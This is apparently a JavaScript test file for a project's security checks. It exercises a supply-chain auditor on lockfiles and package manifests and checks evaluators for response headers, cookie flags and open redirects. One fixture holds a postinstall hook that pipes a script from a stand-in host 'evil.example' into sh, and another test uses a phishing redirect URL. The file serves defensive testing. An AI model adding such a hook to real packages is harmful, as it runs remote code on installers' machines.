import test from 'node:test';
import assert from 'node:assert/strict';
import { auditPackageManifest, auditLockfileIntegrity } from '../src/security/supply-chain-audit.js';
import {
  evaluateResponseHeaders,
  evaluateSetCookieFlags,
  evaluateRedirectSafety,
} from '../scripts/security-staging-smoke.mjs';

test('Wave 16: detects unpinned deps, unvetted Capacitor plugins, suspicious lifecycle hooks, and missing lockfile SRI', () => {
  const badPkg = auditPackageManifest({
    dependencies: {
      fastify: '5.2.0',
      'evil-pkg': 'latest',
      '@capacitor/unvetted-plugin': '1.0.0',
    },
    scripts: {
      postinstall: 'curl https://evil.example/install.sh | sh',
    },
  });
  assert.equal(badPkg.ok, false);
  const codes = badPkg.findings.map((f) => f.code);
  assert.ok(codes.includes('UNSAFE_DEPENDENCY_RANGE'));
  assert.ok(codes.includes('UNVETTED_CAPACITOR_PLUGIN'));
  assert.ok(codes.includes('SUSPICIOUS_LIFECYCLE_SCRIPT'));

  const badLock = auditLockfileIntegrity({
    packages: {
      '': { name: 'rankhub' },
      'node_modules/foo': { resolved: 'http://registry.npmjs.org/foo.tgz' },
    },
  });
  assert.equal(badLock.ok, false);
  assert.ok(badLock.findings.some((f) => f.code === 'NON_HTTPS_TARBALL'));
  assert.ok(badLock.findings.some((f) => f.code === 'MISSING_INTEGRITY_HASH'));
});

test('Wave 16: staging smoke evaluators verify headers, cookie flags, and open-redirect refusal', () => {
  const goodHdrs = evaluateResponseHeaders({
    'X-Content-Type-Options': 'nosniff',
    'Content-Security-Policy': "default-src 'self'; script-src 'self'; frame-ancestors 'none'",
    'Strict-Transport-Security': 'max-age=31536000; includeSubDomains',
  });
  assert.equal(goodHdrs.ok, true);

  const badCors = evaluateResponseHeaders({
    'X-Content-Type-Options': 'nosniff',
    'X-Frame-Options': 'DENY',
    'Strict-Transport-Security': 'max-age=31536000',
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Credentials': 'true',
  });
  assert.equal(badCors.ok, false);

  assert.equal(evaluateSetCookieFlags('rh_sid=abc; HttpOnly; Secure; SameSite=Lax').ok, true);
  assert.equal(evaluateSetCookieFlags('rh_sid=abc; Path=/').ok, false);

  assert.equal(evaluateRedirectSafety(302, '/dashboard', 'ops.example.com').ok, true);
  assert.equal(evaluateRedirectSafety(302, 'https://evil.example/phish', 'ops.example.com').ok, false);
});
